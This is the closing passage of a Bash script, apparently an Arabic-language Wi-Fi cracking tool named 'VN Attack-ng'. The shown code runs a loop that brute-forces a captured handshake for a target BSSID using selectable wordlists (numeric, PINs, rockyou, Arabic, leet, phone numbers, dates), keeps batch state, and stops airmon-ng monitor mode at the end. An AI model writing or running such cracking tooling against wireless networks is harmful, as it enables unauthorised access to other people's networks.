                echo -e "  ${GREEN}$t${NC}: ${b:-0} دفعة (=$(( ${b:-0} * 100000 )) كلمة جُرّبت)"
            done
            echo ""
            read -p "اضغط Enter..." _
            ;;
        R|r)
            read -p "متأكد؟ سيتم مسح كل الحالات [y/n]: " CONF
            [[ "$CONF" =~ ^[yY] ]] && { > "$STATE_FILE"; echo -e "${GREEN}[✓] تم${NC}"; }
            ;;
        X|x) exit 0 ;;
        *) echo -e "${RED}[!] اختيار غير صالح${NC}" ;;
    esac
done

# ========== 8. الكسر ==========
while true; do
    crack_with_batches "$CT" "$CAPF" "$TBSSID"
    R=$?
    [ $R -eq 0 ] && break
    if [ $R -eq 2 ]; then
        echo -e "\n${CYAN}اختر نوعاً آخر:${NC}"
        echo "1)أرقام8  2)أرقام6  3)PINs   4)حروف صغيرة  5)حروف كبيرة"
        echo "6)مختلط  7)alphanum 8)hex    9)rockyou    10)ذكي"
        echo "11)شائع  12)عربي   13)leet   14)هواتف     15)تواريخ"
        read -p "اختيارك: " NT
        case $NT in
            1) CT="numbers";; 2) CT="numbers6";; 3) CT="pins";;
            4) CT="lowercase";; 5) CT="uppercase";; 6) CT="mixedcase";;
            7) CT="alphanum";; 8) CT="hex";; 9) CT="rockyou";;
            10) sed -i '/^smart_/d' "$STATE_FILE"; CT="smart";;
            11) CT="common";; 12) CT="arabic";;
            13) sed -i '/^leet_/d' "$STATE_FILE"; CT="leet";;
            14) CT="phones";; 15) CT="dates";;
            *) break ;;
        esac
    else
        break
    fi
done

# ========== 9. تنظيف ==========
echo ""
read -p "إيقاف وضع المراقبة؟ [y/n]: " ANS
[[ "$ANS" =~ ^[yY] ]] && { airmon-ng stop $MON_IF &>/dev/null; echo -e "${GREEN}[✓] تم${NC}"; }

echo -e "\n${MAGENTA}${BOLD}════════════════════════════════════════════════════════${NC}"
echo -e "${YELLOW}${BOLD}                   VN Attack-ng${NC}"
echo -e "${GREEN}${BOLD}            مصمم الأداة: وليد زكريا عصمت${NC}"
echo -e "${MAGENTA}${BOLD}════════════════════════════════════════════════════════${NC}"
